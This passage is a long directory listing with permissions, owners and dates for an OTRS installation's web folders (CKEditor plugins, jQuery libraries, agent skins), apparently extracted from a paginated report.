  drwxrwsr-x. 2 otrs apache 31 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/jquery-
validate-1.14.0
  drwxrwsr-x. 2 otrs apache 37 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/jquery-ui-
touch-punch-0.2.3
  drwxrwsr-x. 2 otrs apache 37 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/qunit-1.19.0
  drwxrwsr-x. 2 otrs apache 30 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/jquery-
migrate-1.2.1
  drwxrwsr-x. 2 otrs apache 23 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/farahey-0.5
  drwxrwsr-x. 6 otrs apache 4096 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/lang
  drwxrwsr-x. 5 otrs apache 47 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/skins

## Page 263

drwxrwsr-x. 3 otrs apache 4096 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/skins/kama
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/skins/kama/images
  drwxrwsr-x. 3 otrs apache 4096 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/skins/moono
  drwxrwsr-x. 3 otrs apache 4096 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/skins/moono/images
  drwxrwsr-x. 2 otrs apache 75 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/skins/moono/images/hidpi
  drwxrwsr-x. 4 otrs apache 4096 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/skins/bootstrapck
  drwxrwsr-x. 3 otrs apache 16 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/skins/bootstrapck/.temp
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/skins/bootstrapck/.temp/css
  drwxrwsr-x. 3 otrs apache 103 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/skins/bootstrapck/images
  drwxrwsr-x. 2 otrs apache 75 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/skins/bootstrapck/images/hidpi
  drwxrwsr-x. 2 otrs apache 22 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/adapters
  drwxrwsr-x. 55 otrs apache 4096 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins
  drwxrwsr-x. 3 otrs apache 20 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/div
  drwxrwsr-x. 2 otrs apache 19 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/div/dialogs
  drwxrwsr-x. 2 otrs apache 22 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/xml
  drwxrwsr-x. 2 otrs apache 22 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/ajax
  drwxrwsr-x. 3 otrs apache 20 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/find
  drwxrwsr-x. 2 otrs apache 20 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/find/dialogs
  drwxrwsr-x. 4 otrs apache 33 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/link
  drwxrwsr-x. 2 otrs apache 36 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/link/dialogs
  drwxrwsr-x. 3 otrs apache 35 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/link/images
  drwxrwsr-x. 2 otrs apache 23 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/link/images/hidpi
  drwxrwsr-x. 2 otrs apache 22 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/codesnippetgeshi
  drwxrwsr-x. 2 otrs apache 22 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/divarea
  drwxrwsr-x. 3 otrs apache 20 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/about

## Page 264

drwxrwsr-x. 3 otrs apache 57 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/about/dialogs
  drwxrwsr-x. 2 otrs apache 30 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/about/dialogs/hidpi
  drwxrwsr-x. 3 otrs apache 34 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/embed
  drwxrwsr-x. 3 otrs apache 34 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/embed/icons
  drwxrwsr-x. 2 otrs apache 22 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/embed/icons/hidpi
  drwxrwsr-x. 4 otrs apache 33 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/flash
  drwxrwsr-x. 2 otrs apache 21 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/flash/dialogs
  drwxrwsr-x. 2 otrs apache 28 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/flash/images
  drwxrwsr-x. 4 otrs apache 33 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/forms
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/forms/dialogs
  drwxrwsr-x. 2 otrs apache 28 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/forms/images
  drwxrwsr-x. 6 otrs apache 72 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/image
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/image/lang
  drwxrwsr-x. 2 otrs apache 21 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/image/dialogs
  drwxrwsr-x. 3 otrs apache 34 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/image/icons
  drwxrwsr-x. 2 otrs apache 22 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/image/icons/hidpi
  drwxrwsr-x. 2 otrs apache 24 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/image/images
  drwxrwsr-x. 3 otrs apache 20 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/table
  drwxrwsr-x. 2 otrs apache 21 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/table/dialogs
  drwxrwsr-x. 3 otrs apache 20 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/colordialog
  drwxrwsr-x. 2 otrs apache 27 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/colordialog/dialogs
  drwxrwsr-x. 5 otrs apache 59 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/sourcedialog
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/sourcedialog/lang
  drwxrwsr-x. 2 otrs apache 28 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/sourcedialog/dialogs
  drwxrwsr-x. 3 otrs apache 68 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/sourcedialog/icons

## Page 265

drwxrwsr-x. 2 otrs apache 56 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/sourcedialog/icons/hidpi
  drwxrwsr-x. 2 otrs apache 22 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/autogrow
  drwxrwsr-x. 2 otrs apache 22 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/autolink
  drwxrwsr-x. 3 otrs apache 19 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/pagebreak
  drwxrwsr-x. 2 otrs apache 26 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/pagebreak/images
  drwxrwsr-x. 6 otrs apache 72 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/mathjax
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/mathjax/lang
  drwxrwsr-x. 2 otrs apache 23 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/mathjax/dialogs
  drwxrwsr-x. 3 otrs apache 36 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/mathjax/icons
  drwxrwsr-x. 2 otrs apache 24 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/mathjax/icons/hidpi
  drwxrwsr-x. 2 otrs apache 23 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/mathjax/images
  drwxrwsr-x. 2 otrs apache 22 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/menubutton
  drwxrwsr-x. 4 otrs apache 47 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/embedbase
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/embedbase/lang
  drwxrwsr-x. 2 otrs apache 25 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/embedbase/dialogs
  drwxrwsr-x. 2 otrs apache 22 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/bbcode
  drwxrwsr-x. 6 otrs apache 95 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/aspell
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/aspell/lang
  drwxrwsr-x. 2 otrs apache 22 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/aspell/dialogs
  drwxrwsr-x. 2 otrs apache 27 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/aspell/icons
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/aspell/spellerpages
  drwxrwsr-x. 3 otrs apache 20 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/tabletools
  drwxrwsr-x. 2 otrs apache 25 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/tabletools/dialogs
  drwxrwsr-x. 2 otrs apache 22 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/iframedialog
  drwxrwsr-x. 2 otrs apache 32 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/dialog

## Page 266

drwxrwsr-x. 3 otrs apache 20 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/a11yhelp
  drwxrwsr-x. 3 otrs apache 35 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/a11yhelp/dialogs
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/a11yhelp/dialogs/lang
  drwxrwsr-x. 3 otrs apache 19 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/showblocks
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/showblocks/images
  drwxrwsr-x. 4 otrs apache 33 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/iframe
  drwxrwsr-x. 2 otrs apache 22 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/iframe/dialogs
  drwxrwsr-x. 2 otrs apache 28 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/iframe/images
  drwxrwsr-x. 2 otrs apache 22 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/stylesheetparser
  drwxrwsr-x. 3 otrs apache 20 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/image2
  drwxrwsr-x. 2 otrs apache 22 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/image2/dialogs
  drwxrwsr-x. 3 otrs apache 34 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/splitquote
  drwxrwsr-x. 3 otrs apache 39 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/splitquote/icons
  drwxrwsr-x. 2 otrs apache 27 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/splitquote/icons/hidpi
  drwxrwsr-x. 3 otrs apache 19 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/magicline
  drwxrwsr-x. 3 otrs apache 52 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/magicline/images
  drwxrwsr-x. 2 otrs apache 40 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/magicline/images/hidpi
  drwxrwsr-x. 6 otrs apache 69 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/uicolor
  drwxrwsr-x. 3 otrs apache 32 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/uicolor/yui
  drwxrwsr-x. 2 otrs apache 102 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/uicolor/yui/assets
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/uicolor/lang
  drwxrwsr-x. 2 otrs apache 23 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/uicolor/dialogs
  drwxrwsr-x. 3 otrs apache 36 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/uicolor/icons
  drwxrwsr-x. 2 otrs apache 24 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/uicolor/icons/hidpi
  drwxrwsr-x. 5 otrs apache 59 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/placeholder

## Page 267

drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/placeholder/lang
  drwxrwsr-x. 2 otrs apache 27 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/placeholder/dialogs
  drwxrwsr-x. 3 otrs apache 40 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/placeholder/icons
  drwxrwsr-x. 2 otrs apache 28 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/placeholder/icons/hidpi
  drwxrwsr-x. 3 otrs apache 20 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/specialchar
  drwxrwsr-x. 3 otrs apache 38 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/specialchar/dialogs
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/specialchar/dialogs/lang
  drwxrwsr-x. 3 otrs apache 34 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/embedsemantic
  drwxrwsr-x. 3 otrs apache 42 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/embedsemantic/icons
  drwxrwsr-x. 2 otrs apache 30 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/embedsemantic/icons/hidpi
  drwxrwsr-x. 4 otrs apache 33 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/smiley
  drwxrwsr-x. 2 otrs apache 22 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/smiley/dialogs
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/smiley/images
  drwxrwsr-x. 3 otrs apache 33 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/elementspath
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/elementspath/lang
  drwxrwsr-x. 3 otrs apache 20 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/liststyle
  drwxrwsr-x. 2 otrs apache 25 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/liststyle/dialogs
  drwxrwsr-x. 2 otrs apache 22 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/adobeair
  drwxrwsr-x. 3 otrs apache 19 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/widget
  drwxrwsr-x. 2 otrs apache 23 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/widget/images
  drwxrwsr-x. 3 otrs apache 33 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/devtools
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/devtools/lang
  drwxrwsr-x. 3 otrs apache 33 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/autoembed
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/autoembed/lang
  drwxrwsr-x. 3 otrs apache 19 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/pastefromword

## Page 268

drwxrwsr-x. 2 otrs apache 23 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/pastefromword/filter
  drwxrwsr-x. 4 otrs apache 45 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/language
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/language/lang
  drwxrwsr-x. 3 otrs apache 37 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/language/icons
  drwxrwsr-x. 2 otrs apache 25 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/language/icons/hidpi
  drwxrwsr-x. 3 otrs apache 20 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/clipboard
  drwxrwsr-x. 2 otrs apache 21 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/clipboard/dialogs
  drwxrwsr-x. 2 otrs apache 22 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/sharedspace
  drwxrwsr-x. 2 otrs apache 22 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/tableresize
  drwxrwsr-x. 6 otrs apache 69 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/codesnippet
  drwxrwsr-x. 3 otrs apache 22 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/codesnippet/lib
  drwxrwsr-x. 3 otrs apache 93 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/codesnippet/lib/highlight
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/codesnippet/lib/highlight/styles
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/codesnippet/lang
  drwxrwsr-x. 2 otrs apache 27 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/codesnippet/dialogs
  drwxrwsr-x. 3 otrs apache 40 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/codesnippet/icons
  drwxrwsr-x. 2 otrs apache 28 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/codesnippet/icons/hidpi
  drwxrwsr-x. 5 otrs apache 59 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/docprops
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/docprops/lang
  drwxrwsr-x. 2 otrs apache 24 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/docprops/dialogs
  drwxrwsr-x. 3 otrs apache 60 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/docprops/icons
  drwxrwsr-x. 2 otrs apache 48 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/docprops/icons/hidpi
  drwxrwsr-x. 2 otrs apache 25 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/preview
  drwxrwsr-x. 4 otrs apache 36 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/templates
  drwxrwsr-x. 2 otrs apache 45 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/templates/dialogs

## Page 269

drwxrwsr-x. 3 otrs apache 36 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/templates/templates
  drwxrwsr-x. 2 otrs apache 66 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/ckeditor-
4.5.4/plugins/templates/templates/images
  drwxrwsr-x. 2 otrs apache 29 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/jquery-jstree-
3.1.1
  drwxrwsr-x. 2 otrs apache 40 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/jquery-
browser-detection
  drwxrwsr-x. 2 otrs apache 23 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/jsplumb-1.6.4
  drwxrwsr-x. 2 otrs apache 22 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/jquery-2.1.4
  drwxrwsr-x. 2 otrs apache 25 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/jquery-ui-
1.11.4
  drwxrwsr-x. 2 otrs apache 26 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/momentjs-
2.10.6
  drwxrwsr-x. 2 otrs apache 26 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/StringView-8
  drwxrwsr-x. 3 otrs apache 37 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/nvd3-1.7.1
  drwxrwsr-x. 2 otrs apache 63 Feb 5 2016 /opt/otrs/var/httpd/htdocs/js/thirdparty/nvd3-
1.7.1/models
  drwxrws---. 2 apache apache 4096 Apr 9 19:52 /opt/otrs/var/httpd/htdocs/js/js-cache
  drwxrwsr-x. 4 otrs apache 33 Feb 5 2016 /opt/otrs/var/httpd/htdocs/skins
  drwxrwsr-x. 6 otrs apache 60 Feb 5 2016 /opt/otrs/var/httpd/htdocs/skins/Agent
  drwxrwsr-x. 3 otrs apache 16 Feb 5 2016 /opt/otrs/var/httpd/htdocs/skins/Agent/slim
  drwxrwsr-x. 2 otrs apache 49 Feb 5 2016 /opt/otrs/var/httpd/htdocs/skins/Agent/slim/css
  drwxrwsr-x. 5 otrs apache 42 Feb 5 2016 /opt/otrs/var/httpd/htdocs/skins/Agent/default
  drwxrwsr-x. 3 otrs apache 4096 Feb 5 2016 /opt/otrs/var/httpd/htdocs/skins/Agent/default/css
  drwxrwsr-x. 7 otrs apache 100 Feb 5 2016
/opt/otrs/var/httpd/htdocs/skins/Agent/default/css/thirdparty
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016
/opt/otrs/var/httpd/htdocs/skins/Agent/default/css/thirdparty/fontawesome
  drwxrwsr-x. 2 otrs apache 33 Feb 5 2016
/opt/otrs/var/httpd/htdocs/skins/Agent/default/css/thirdparty/fullcalendar-2.4.0
  drwxrwsr-x. 3 otrs apache 39 Feb 5 2016
/opt/otrs/var/httpd/htdocs/skins/Agent/default/css/thirdparty/ui-theme
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016
/opt/otrs/var/httpd/htdocs/skins/Agent/default/css/thirdparty/ui-theme/images
  drwxrwsr-x. 3 otrs apache 20 Feb 5 2016
/opt/otrs/var/httpd/htdocs/skins/Agent/default/css/thirdparty/jstree-theme
  drwxrwsr-x. 2 otrs apache 71 Feb 5 2016
/opt/otrs/var/httpd/htdocs/skins/Agent/default/css/thirdparty/jstree-theme/default
  drwxrwsr-x. 2 otrs apache 22 Feb 5 2016
/opt/otrs/var/httpd/htdocs/skins/Agent/default/css/thirdparty/nvd3-1.7.1
  drwxrwsr-x. 4 otrs apache 4096 Feb 5 2016 /opt/otrs/var/httpd/htdocs/skins/Agent/default/img
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016
/opt/otrs/var/httpd/htdocs/skins/Agent/default/img/icons
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016
/opt/otrs/var/httpd/htdocs/skins/Agent/default/img/source
  drwxrws---. 2 apache apache 4096 Apr 9 19:53
